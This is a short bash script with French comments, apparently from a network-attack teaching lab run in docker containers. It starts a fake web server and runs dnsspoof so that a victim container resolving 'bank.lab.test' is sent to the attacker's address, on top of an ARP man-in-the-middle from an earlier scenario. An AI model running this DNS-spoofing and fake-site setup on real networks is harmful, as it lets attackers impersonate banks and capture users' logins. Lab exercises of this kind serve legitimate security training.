#!/usr/bin/env bash
set -euo pipefail

IFACE="${IFACE:-eth1}"
BASE="$(cd "$(dirname "$0")/.." && pwd)"

echo "[*] Demarrage du faux site web sur le port 80..."
python3 -m http.server 80 --directory "$BASE/web" >/tmp/fakeweb.log 2>&1 &
echo $! > /tmp/fakeweb.pid

echo "[*] DNS spoofing des reponses resolver -> victime..."
dnsspoof -i "$IFACE" -f "$BASE/hosts.txt" "udp port 53" \
  >/tmp/dnsspoof.log 2>&1 &
echo $! > /tmp/dnsspoof.pid

sleep 1
echo "[+] Actif. Verification :"
echo "    docker exec victim getent hosts bank.lab.test"
echo "    -> doit renvoyer 172.20.0.66"
echo "[+] Le MITM ARP du scenario 1 doit rester actif."
echo "[+] Arret : sudo bash scripts/restore.sh"
